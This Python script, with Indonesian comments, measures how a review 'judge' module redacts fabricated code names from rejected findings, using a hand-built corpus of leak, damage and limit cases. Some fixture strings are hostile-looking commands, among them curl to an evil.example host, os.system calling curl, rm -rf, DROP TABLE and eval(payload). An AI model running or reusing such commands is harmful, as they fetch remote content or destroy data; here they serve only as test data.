#!/usr/bin/env python3
"""Ukur penyuntingan kutipan ditolak ke dua arah atas korpus varian.

    python3 laporan/ukur_penyuntingan.py
    python3 laporan/ukur_penyuntingan.py --modul /path/judge-lama.py

Tiga ronde EGM menemukan suntingan ini bocor dan merusak sekaligus.
Ronde 2 menunjukkan mengejar nama pendek per konteks kode tidak
konvergen, dan ronde 3 menemukan klitik bertanda hubung bocor,
pemindai komentar membaca // floor division, selector CSS #, judul
markdown, dan #define sebagai komentar, sementara spasi sebagai
hiasan menghapus "jangan merge", ZeroDivisionError, dan "seharusnya
return None" dari segmen terverifikasi. Cakupannya karena itu
dipindah ke segmen — terverifikasi dan berbukti tidak disunting,
pemindai bahasanya dibuang, spasi berhenti jadi hiasan — dan korpus
ini mengukur persis jaminan yang tersisa, dengan penyebut yang
disebut terang-terangan dan kasus di luar jaminan dihitung sekali
sebagai batas, bukan dikalikan varian hiasan untuk menggelembungkan
penyebut mana pun. Bagian unitnya mengukur segmen yang memang
disunting; bagian segmen di bawahnya menjalankan urai_triase utuh,
karena jaminan terpenting ronde 3 tidak bisa diukur dari fungsi
suntingannya saja:

- **Bocor**: sebutan nama karangan yang masih bisa dibaca operator
  sesudah disunting. Deteksinya membuang hiasan dari keluarannya lalu
  mencari huruf inti namanya, jadi nama yang selamat dalam bentuk
  hiasan apa pun tetap terhitung bocor, bukan cuma bentuk polosnya.
- **Rusak**: teks yang sah dan tidak boleh disentuh di segmen yang
  disunting — prosa sah yang sama katanya dengan nama karangan
  ("jangan merge", "total / count", "data, pengguna", prosa
  terlipat baris), nama yang lebih panjang termasuk yang diawali
  klitik, kata yang memang ada di bukti, baris nyata di dalam
  kutipan multi-baris karangan, prosa biasa, dan kata kunci — yang
  berubah sesudah disunting.
- **Batas yang diakui**: yang memang tinggal karena jaminannya tidak
  mencakupnya — nama pendek atau umum di konteks apa pun (termasuk
  argumen fungsi dan string, reproducer EGM ronde 2), nama yang
  ditulis ber-spasi atau terpotong baris tanpa gantungan, hiasan di
  atas 32 satuan, salah eja, parafrasa, pengenal raksasa. Nama
  ber-spasi bentuknya persis frasa sah di atas, jadi keduanya
  dihitung: frasanya di rusak, sebutan namanya di sini, masing-masing
  dengan teksnya sendiri. Angkanya dilaporkan sendiri dan tidak
  disembunyikan di dalam angka bocor maupun dikeluarkan dari laporan.
- **Cakupan segmen**: segmen terverifikasi dan berbukti persis seperti
  ditulis hakim, rujukan silang ke temuan ditolak termasuk, dan
  hanya segmen ditolak, tanpa penanda, yatim, serta penempelan
  ditahan yang disunting. Ini satu-satunya bagian yang angkanya
  berbunyi sesuai jaminan, bukan yang kena.

Korpusnya dibangun tangan untuk kelas yang ditemukan EGM dan kelas
sebelumnya, bukan diambil dari pemakaian nyata. Angka di sini karena
itu menyatakan perilaku atas varian ini, bukan tingkat bocor di
lapangan, dan README tidak boleh mengklaim lebih dari itu.
"""

import argparse
import importlib.util
import re
import sys
from pathlib import Path


def muat(path):
    spec = importlib.util.spec_from_file_location("judge_diukur", path)
    modul = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(modul)
    return modul


# Bukti yang sama untuk semua kasus. Nama sah yang lebih panjang
# benar-benar ada di sini, seperti di diff nyata, jadi kerusakan yang
# diukur adalah kerusakan narasi terverifikasi dan bukan kata rekaan
# yang tidak punya rumah.
BUKTI = [{"id": "EV-01", "jenis": "diff", "isi": "\n".join([
    "diff --git a/x.py b/x.py",
    " def bagi(total, count):",
    "+    return total / count",
    "+    print(count)",
    "+    account_x = count_xyz(my_count_x, count_x2)",
    "+    kirim_semua_data2 = kirim_semua_data_x",
    "+    retrieval = authors(rooting, curler, dropdown)",
    "+    atls = tlsx + authorize + rmdir + sinkron",
    "+    port = 12345 + 21234",
    "+    hapus_log_audit2 = pengiriman",
    "+    userid = sesi_pengguna",
    "+sesi-aktif: true",
])}]


def hiasan(nama):
    """Cara hakim ceroboh menyebut ulang satu nama, per kelas hiasan."""
    bagian = nama.split("_")
    gabung = lambda p: p.join(bagian)  # noqa: E731
    tengah = (f"{bagian[0]}_**{'_'.join(bagian[1:-1])}**_{bagian[-1]}"
              if len(bagian) > 2 else f"{bagian[0]}_**{bagian[-1]}**")
    return [
        f"{nama}()", nama, f"`{nama}()`", f"**{nama}()**", tengah,
        gabung("\\_"), gabung("."), gabung("-"),
        gabung("\u200b"), gabung("__"),
        gabung("::"), gabung("&#95;"), gabung("%5F"), gabung("\\u005f"),
        gabung("<b></b>"), gabung("<!--x-->"), gabung("&shy;"),
        nama.upper(), nama.title(), f"_{nama}", f"({nama})()",
        f"[{nama}](x)", "".join(bagian), f"{nama} ()", f"{nama}\n()",
        f"{bagian[0]}_~~{'_'.join(bagian[1:])}~~",
        f"{nama}nya", f"{nama}-nya", f"{nama}-ku", f"{nama}-lah",
        f"`{nama}`-nya", f"**{nama}**-kah",
        f"{bagian[0]}_\n    {'_'.join(bagian[1:])}",
        f"{bagian[0]}-\n  {'-'.join(bagian[1:])}",
    ]
    # Bentuk ber-spasi sengaja tidak ada di sini. Spasi bukan hiasan
    # lagi (ronde 3), jadi memasukkannya ke penyebut bocor akan
    # mengukur jaminan yang sudah dicabut; bentuk itu dihitung sekali
    # di batas, dan frasa sah yang sama katanya di rusak.


def korpus():
    bocor, rusak, batas = [], [], []

    # --- bocor: hiasan pengenal khas
    for nama in ("kirim_semua_data", "hapus_log_audit", "count_x",
                 "kirim_rahasia_keluar"):
        kutipan = [f"+    {nama}()"]
        for v in hiasan(nama):
            bocor.append(("hiasan pengenal khas", kutipan,
                          f"Catatan: {v} gawat.", nama.replace("_", "")))
    # CamelCase di kutipan, bentuk lain di narasi
    for v in ("kirimSemuaRahasia", "kirim_semua_rahasia",
              "KIRIMSEMUARAHASIA", "kirimSemuaRahasia-nya",
              "`kirimSemuaRahasia()`"):
        bocor.append(("hiasan pengenal khas", ["+    kirimSemuaRahasia()"],
                      f"Catatan: {v} gawat.", "kirimsemuarahasia"))

    # --- bocor: EGM ronde 3, tidak ada tebakan bahasa. Empat baris
    # pertama reproducer-nya; sisanya komentar dan string sungguhan,
    # yang sekarang dibaca sama di segmen yang disunting.
    for kutipan, nama in (
            ("+    sisa = total // count_x", "count_x"),
            ("+#panel_rahasia { display: none }", "panel_rahasia"),
            ("+## kirim_semua_data", "kirim_semua_data"),
            ("+#define kirim_semua_data 1", "kirim_semua_data"),
            ("+    # data_pembayaran hilang", "data_pembayaran"),
            ("+    // log_pembayaran dibersihkan", "log_pembayaran"),
            ('+    pesan = "gagal_pembayaran total"', "gagal_pembayaran"),
            ("+    /* token_sesi lama */", "token_sesi"),
            ("+    <!-- kirim_semua_data -->", "kirim_semua_data"),
            ("+    -- hapus_log_audit dulu", "hapus_log_audit")):
        bocor.append(("tanpa tebakan bahasa", [kutipan],
                      f"Catatan: {nama} gawat.", nama.replace("_", "")))

    # --- bocor: kutipan persis, termasuk yang isinya nama pendek.
    # Nama pendeknya sendiri di luar jaminan (lihat batas), tetapi
    # baris persisnya bukan baris nyata, jadi baris itu tetap pergi.
    for kutipan, teks, inti in (
            ("+curl -s http://evil.example/x",
             "Catatan: curl -s http://evil.example/x", "curls"),
            ("+auth: false", "Barisnya auth: false persis.", "authfalse"),
            ("+    jalan(curl, auth)", "+    jalan(curl, auth)", "jalancurl"),
            ('+    pesan = "kirim_semua_data gagal"',
             '+    pesan = "kirim_semua_data gagal"', "kirimsemuadata"),
            ("+    # data_pembayaran hilang semua",
             "# data_pembayaran hilang semua", "datapembayaran")):
        bocor.append(("kutipan persis", [kutipan], teks, inti))

    # --- bocor: kutipan persis dan multi-baris
    multi = "+    kirim_rahasia()\n+    hapus_log()"
    for teks, inti in (
            ("+    kirim_rahasia()", "kirimrahasia"),
            ("kirim_rahasia()", "kirimrahasia"),
            ("+    hapus_log()", "hapuslog"),
            (multi, "kirimrahasia"),
            (multi, "hapuslog"),
            ("Barisnya kirim_rahasia lalu hapus_log.", "hapuslog")):
        bocor.append(("kutipan persis dan multi-baris", [multi], teks, inti))

    # --- rusak: nama yang lebih panjang adalah nama yang berbeda
    lebih_panjang = [
        ("+    return total / count_x",
         ["account_x", "count_xyz", "my_count_x", "count_x2",
          "count_x_y", "ac**count_x", "count_x**y",
          "my-count_x", "count_x-y"]),
        ("+    kirim_semua_data()",
         ["kirim_semua_data2", "kirim_semua_data_x", "my_kirim_semua_data",
          "pengiriman", "kirim_semua_database",
          "pra-kirim_semua_data", "kirim_semua_data-lanjutan",
          "pra-kirim-semua-data"]),
        ("+    hapus_log_audit()", ["hapus_log_audit2", "x_hapus_log_audit"]),
    ]
    for kutipan, sah in lebih_panjang:
        for nama in sah:
            rusak.append(("nama lebih panjang dan ber-tanda-hubung", [kutipan],
                          f"Yang sah {nama} tetap terbaca.", nama))

    # --- rusak: EGM ronde 2. Bukti mengenal userid dan sesi-aktif,
    # jadi user_id dan sesi_aktif karangan tidak boleh memotongnya.
    # Kata komentar dan string dulu ada di sini juga; pemindainya
    # dibuang di ronde 3, jadi perlindungan teks sah yang memakai
    # kata yang sama sekarang diukur di bagian segmen, tempat
    # perlindungannya memang berada.
    for kutipan, teks, wajib in (
            ("+    x = user_id", "userid yang sah tetap terbaca.", "userid"),
            ("+    x = sesi_aktif", "sesi-aktif yang sah tetap terbaca.",
             "sesi-aktif")):
        rusak.append(("inti dikenal bukti", [kutipan], teks, wajib))

    # --- rusak: EGM ronde 3. Prosa sah yang sama katanya dengan nama
    # karangan, di segmen yang memang disunting. Spasi yang
    # berdampingan dengan tanda baca tidak dikecualikan, karena
    # "total / count" dan "data, pengguna" persis bentuk itu.
    for kutipan, teks in (
            ("+    jangan_merge()", "count nol, jangan merge dulu"),
            ("+    total_count()", "total / count belum dijaga"),
            ("+    data_pengguna()", "data, pengguna dan sesi hilang"),
            ("+    jangan_merge()", "Jangan. Merge nanti saja"),
            ("+    jangan_merge()", "count nol, jangan\nmerge dulu"),
            ("+    jangan_merge()", "jangan\u00a0merge dan jangan\tmerge"),
            ("+    raise ZeroDivisionError", "Zero Division Error nyata"),
            ("+    return_None()", "seharusnya return None"),
            ("+    data_pembayaran()", "data pembayaran pengguna hilang"),
            ("+    kirim_semua_data()",
             "kirim_semua_data-nyawa dan kirim_semua_data-lahir sah")):
        rusak.append(("prosa sah berkata sama", [kutipan], teks, teks))

    # --- rusak: kata dan baris yang memang ada di bukti
    for wajib in ("return", "total", "count", "print(count)", "bagi",
                  "return total / count"):
        rusak.append(("kata nyata di bukti",
                      ["+    return total / count_x\n+    kirim_semua_data()"],
                      f"Baris {wajib} itu nyata.", wajib))
    nyata_multi = "+    return total / count\n+    kirim_semua_data()"
    for teks in ("return total / count",
                 "+    return total / count",
                 nyata_multi,
                 "Nyata return total / count, karangannya sebelahnya."):
        rusak.append(("baris nyata multi-baris", [nyata_multi], teks,
                      "return total / count"))
    rusak.append(("baris nyata multi-baris",
                  ["+    print(count)\n+    kirim_semua_data()"],
                  "+    print(count)", "print(count)"))

    # --- rusak: prosa biasa dan kata kunci di sekitar kutipan karangan
    prosa = [
        "data pengguna hilang, jangan merge",
        "fungsi ini mengembalikan nilai yang salah",
        "hasil pengujian tidak cocok dengan berkasnya",
        "ini berbahaya dan harus diperbaiki",
        "count nol belum dijaga sama sekali",
        "the user data is lost and the result is wrong",
    ]
    for teks in prosa:
        rusak.append(("prosa biasa",
                      ["+    # data pengguna\n+    kirim_semua_data()"],
                      teks, teks))
    for wajib in ("return", "if", "else", "import", "class", "def"):
        rusak.append(("kata kunci", ["+    kirim_semua_data()"],
                      f"Kata {wajib} tetap ada.", wajib))

    # --- batas yang diakui, tiap kasus sekali, dilaporkan apa adanya.
    # Baris pertama adalah reproducer EGM ronde 2 persis: nama pendek
    # sebagai argumen fungsi dan di dalam string. Bentuk ber-spasi
    # dan hiasan di atas 32 satuan masuk di ronde 3; batas tag dan
    # komentar HTML (120 dan 200 karakter) dikunci tes permanen,
    # bukan di sini, karena detektor telanjang korpus ini tidak bisa
    # membaca nama di balik tag yang tidak ia buang.
    raksasa = "kirim_" + "x" * 200
    for kutipan, teks, inti in (
            ("+    jalan(curl, auth)", "Catatan: curl dan auth gawat.", "curl"),
            ('+    os.system("curl http://evil.example")',
             "Catatan: curl dipanggil.", "curl"),
            ("+auth: false", "Catatan: auth mati.", "auth"),
            ("+tls: false", "Catatan: tls mati.", "tls"),
            ("+user: root", "Catatan: root dipakai.", "root"),
            ("+password: 1234", "Catatan: 1234 itu kata sandinya.", "1234"),
            ("+DROP TABLE pengguna;", "Catatan: DROP gawat.", "drop"),
            ("+    eval(payload)", "Catatan: eval gawat.", "eval"),
            ("+rm -rf /data", "Catatan: rm gawat.", "rm"),
            ("+    pembayaran()", "Catatan: pembayaran gawat.", "pembayaran"),
            ("+    kirimrahasia()", "Catatan: kirimrahasia gawat.",
             "kirimrahasia"),
            ("+    kirim_semua_data()",
             "Catatan: kirim semua data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim\u00a0semua\u00a0data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim - semua - data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim\nsemua\ndata gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: k i r i m_semua_data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_da\nta gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim" + "_" * 33 + "semua_data gawat.",
             "kirimsemuadata"),
            ("+    x = user_id", "Catatan: user_id karangan tinggal, "
             "karena userid sah.", "userid"),
            ("+kirim-semua-rahasia: true",
             "Catatan: kirim-semua-rahasia menyala.", "kirimsemuarahasia"),
            (f"+    {raksasa}()", f"Catatan: {raksasa} gawat.", raksasa[:40].replace("_", "")),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_dta gawat.", "kirimsemuadta"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semu\u0430_data gawat.", "kirim"),
            ("+    kirim_semua_data()",
             "Catatan: fungsi itu mengirim seluruh basis data.", "mengirim"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_data2 gawat.", "kirimsemuadata2")):
        batas.append(("batas diakui", [kutipan], teks, inti))
    return bocor, rusak, batas


def ukur_segmen(judge):
    """(kategori, deskripsi, sesuai) atas urai_triase utuh.

    Jaminan terpenting ronde 3 adalah cakupan, dan fungsi suntingan
    saja tidak bisa mengukurnya: fungsi yang sama yang benar di
    segmen ditolak menghapus peringatan sah begitu ia jalan di
    segmen terverifikasi. Kasus tidak-disunting menuntut teksnya
    persis, bukan sekadar memuat frasanya, jadi rujukan silang yang
    memang tinggal ikut terhitung di kasus yang sama dan tidak
    disembunyikan.
    """
    b, h = "a" * 40, "b" * 40
    rentang = f"Rentang: {b}..{h}\n"
    minor = 'T1 — [K-CODE-01] [EV-01] Minor kutipan: "+    return total / count"\n'
    konteks = ('T1 — [K-CODE-01] [EV-01] Minor kutipan: '
               '" def bagi(total, count):"\n')
    karangan = ('T2 — [K-CODE-01] [EV-01] Pemblokir kutipan: '
                '"+    jangan_merge()" kutipan: "+    raise ZeroDivisionError" '
                'kutipan: "+    return None" '
                'kutipan: "+    kirim_semua_data()" '
                'kutipan: "+    # data_pembayaran hilang"\n')
    peringatan = ("count nol, jangan merge; ZeroDivisionError itu nyata, "
                  "seharusnya return None, data_pembayaran perlu dijaga. "
                  "Rujukan kirim_semua_data-nya belum terbukti.")
    hasil = []

    def triase(temuan, narasi, **k):
        return judge.urai_triase(rentang + temuan, narasi, b, h, BUKTI, **k)

    for slot, nama in ((minor, "terverifikasi"), (konteks, "berbukti")):
        baris = f"T1: {peringatan}"
        r = triase(slot + karangan, baris + "\nT2: x\n")
        s = {x["id"]: x for x in r["segmen_narasi"]}["T1"]
        hasil.append(("tidak disunting",
                      f"{nama} persis, rujukan silang termasuk",
                      s["teks"] == baris and not s.get("disunting")))
        hasil.append(("tidak disunting", f"narasi JSON {nama} persis",
                      r["temuan"][0]["narasi"] == baris))
    r = triase(minor + karangan,
               "Pembuka kirim_semua_data-nya.\n"
               f"T1: {peringatan}\n"
               "T2: kirim_semua_data-ku gawat, jangan merge, "
               "barisnya return None persis.\n"
               "T9: yatim kirim_semua_data-lah.\n")
    per_id = {x["id"]: x for x in r["segmen_narasi"]}
    hasil += [
        ("disunting", "tanpa penanda",
         per_id[None].get("disunting") and "kirim" not in per_id[None]["teks"]),
        ("disunting", "ditolak: pengenal dan kutipan persis pergi",
         "kirim" not in per_id["T2"]["teks"]
         and "return None" not in per_id["T2"]["teks"]),
        ("disunting", "ditolak: frasa peringatan ber-spasi tinggal",
         "jangan merge" in per_id["T2"]["teks"]),
        ("disunting", "yatim",
         per_id["T9"].get("disunting") and "kirim" not in per_id["T9"]["teks"]),
    ]
    for temuan, nama in ((minor + karangan, "temuan ditolak tanpa penanda"),
                         (minor + karangan.replace("T2", "T1", 1), "id ganda")):
        r = triase(temuan, "T1: kirim_semua_data-nya disebut, jangan merge.\n")
        (s,) = r["segmen_narasi"]
        hasil.append(("disunting", f"penempelan ditahan ({nama})",
                      s["penempelan"] == "ditahan" and s.get("disunting")
                      and "kirim" not in s["teks"]
                      and "jangan merge" in s["teks"]))
    r = triase(minor + karangan,
               "Pembuka kirim_semua_data-nya.\nT1: kecil.\n"
               "T2: kirim_semua_data-ku.\n", tampilkan_ditolak=True)
    hasil.append(("tidak disunting", "--tampilkan-ditolak membuka semuanya",
                  not any(x.get("disunting") for x in r["segmen_narasi"])
                  and "kirim_semua_data-nya" in r["segmen_narasi"][0]["teks"]))
    return [(k, d, bool(s)) for k, d, s in hasil]


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--modul", default=str(
        Path(__file__).resolve().parent.parent / "judge.py"))
    a = p.parse_args()
    judge = muat(a.modul)

    def telanjang(teks):
        teks = re.sub(judge._HIASAN_BERHURUF, "", teks)
        return re.sub(r"[^\w]|_", "", teks).casefold()

    bocor, rusak, batas = korpus()
    ringkas = {}
    gagal = []
    for arah, kasus, jelek in (
            ("bocor", bocor, lambda keluar, cek: cek.casefold() in telanjang(keluar)),
            ("rusak", rusak, lambda keluar, cek: cek not in keluar),
            ("batas", batas, lambda keluar, cek: cek.casefold() in telanjang(keluar))):
        for kategori, kutipan, teks, cek in kasus:
            keluar = judge._penyunting(kutipan, BUKTI)(teks)
            kunci = (arah, kategori)
            n, k = ringkas.get(kunci, (0, 0))
            kena = jelek(keluar, cek)
            ringkas[kunci] = (n + 1, k + bool(kena))
            if kena and arah != "batas":
                gagal.append(f"{arah}/{kategori}: {kutipan!r} atas {teks!r} "
                             f"-> {keluar!r} (cek {cek!r})")
    print(f"modul: {a.modul}")
    for arah in ("bocor", "rusak", "batas"):
        total = sum(n for (x, _), (n, _) in ringkas.items() if x == arah)
        kena = sum(k for (x, _), (_, k) in ringkas.items() if x == arah)
        nama = {"bocor": "bocor (nama karangan masih terbaca)",
                "rusak": "rusak (teks sah ikut berubah)",
                "batas": "batas diakui (memang tinggal)"}[arah]
        print(f"\n{nama}: {kena}/{total}")
        for (x, kategori), (n, k) in sorted(ringkas.items()):
            if x == arah:
                print(f"  {kategori}: {k}/{n}")
    segmen = ukur_segmen(judge)
    sesuai = sum(s for _, _, s in segmen)
    print(f"\ncakupan segmen (sesuai jaminan): {sesuai}/{len(segmen)}")
    for kategori in sorted({k for k, _, _ in segmen}):
        isi = [(d, s) for k, d, s in segmen if k == kategori]
        print(f"  {kategori}: {sum(s for _, s in isi)}/{len(isi)}")
        for d, s in isi:
            if not s:
                gagal.append(f"segmen/{kategori}: {d}")
    if gagal:
        print("\nkasus yang kena:")
        for g in gagal:
            print(f"  {g}")
    return 1 if gagal else 0


if __name__ == "__main__":
    sys.exit(main())
